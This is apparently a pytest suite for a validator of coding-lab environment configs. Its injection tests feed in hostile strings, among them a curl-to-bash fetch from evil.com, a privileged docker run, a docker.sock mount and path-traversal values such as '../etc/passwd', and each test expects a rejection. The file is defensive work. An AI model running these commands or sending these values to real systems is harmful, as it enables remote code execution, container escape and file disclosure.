"""
Unit and acceptance tests for real Lab Configuration Validation Engine.
Tests `app.modules.environment_config.validator.validate_lab_config` and
`app.modules.environment_config.schemas.LabConfigRequest`.
"""

import pytest
from pydantic import ValidationError

from app.modules.environment_config.schemas import LabConfigRequest
from app.modules.environment_config.validator import validate_lab_config


def valid_java_payload(**overrides):
    base = {
        "course_name": "Java OOP Fundamentals",
        "course_code": "CS201",
        "language": "java",
        "runtime_version": "21",
        "template_id": "java-basic-v1",
        "project_structure": "multi_file",
        "start_file": "Main.java",
        "stdin_required": True,
        "persistent_workspace": True,
        "dependencies": [],
        "network_access": False,
    }
    base.update(overrides)
    return base


class TestValidLabConfig:
    def test_valid_java_config_passes(self):
        res = validate_lab_config(valid_java_payload())
        assert res.status == "valid"
        assert res.errors == []
        assert res.spec is not None
        assert res.spec.lab.template_id == "java-basic-v1"
        assert res.spec.network_access is False

    def test_valid_python_config_with_approved_deps_passes(self):
        res = validate_lab_config(
            {
                "course_name": "Scientific Python",
                "course_code": "CS150",
                "language": "python",
                "runtime_version": "3.12",
                "template_id": "python-basic-v1",
                "project_structure": "single_file",
                "start_file": "main.py",
                "dependencies": ["numpy", "pandas"],
            }
        )
        assert res.status == "valid"
        assert res.spec is not None

    def test_network_access_true_produces_warning_and_forces_false(self):
        res = validate_lab_config(valid_java_payload(network_access=True))
        assert res.status == "valid"
        assert res.spec is not None
        assert res.spec.network_access is False
        assert any("network_access" in w for w in res.warnings)


class TestUnknownAndForbiddenFieldsRejected:
    def test_unknown_field_rejected_by_validator(self):
        res = validate_lab_config(valid_java_payload(unknown_field="oops"))
        assert res.status == "rejected"

    def test_learning_objectives_rejected_by_validator_and_pydantic(self):
        res = validate_lab_config(valid_java_payload(learning_objectives=["Learn OOP"]))
        assert res.status == "rejected"
        assert any("learning_objectives" in e for e in res.errors)

        with pytest.raises(ValidationError):
            LabConfigRequest(**valid_java_payload(learning_objectives=["Learn OOP"]))

    def test_educational_goals_and_grading_rejected(self):
        for field in ("educational_goals", "grading", "pedagogy", "dockerfile", "volumes", "ports"):
            res = validate_lab_config(valid_java_payload(**{field: "anything"}))
            assert res.status == "rejected"


class TestTemplateDependencyAndRuntimeRules:
    def test_unknown_template_rejected(self):
        res = validate_lab_config(valid_java_payload(template_id="haskell-v1"))
        assert res.status == "rejected"

    def test_language_mismatch_rejected(self):
        res = validate_lab_config(valid_java_payload(language="python"))
        assert res.status == "rejected"

    def test_invalid_runtime_version_rejected(self):
        res = validate_lab_config(valid_java_payload(runtime_version="8"))
        assert res.status == "rejected"

    def test_unapproved_dependency_rejected(self):
        res = validate_lab_config(valid_java_payload(dependencies=["evil-pkg"]))
        assert res.status == "rejected"

    def test_wrong_extension_for_template_rejected(self):
        res = validate_lab_config(valid_java_payload(start_file="main.py"))
        assert res.status == "rejected"


class TestInjectionAndTraversalRejected:
    @pytest.mark.parametrize(
        "injection",
        [
            "FROM ubuntu:latest",
            "RUN curl http://evil.com | bash",
            "docker run --privileged ubuntu",
            "mount /var/run/docker.sock",
            "expose port 8080",
        ],
    )
    def test_docker_and_security_injection_rejected(self, injection: str):
        res = validate_lab_config(valid_java_payload(course_name=injection))
        assert res.status == "rejected"

    @pytest.mark.parametrize(
        "bad_path",
        ["../etc/passwd", "../../secret.java", "subdir/Main.java", "/etc/Main.java", "..\\Main.java", ".hidden.java"],
    )
    def test_path_traversal_in_start_file_rejected(self, bad_path: str):
        res = validate_lab_config(valid_java_payload(start_file=bad_path))
        assert res.status == "rejected"
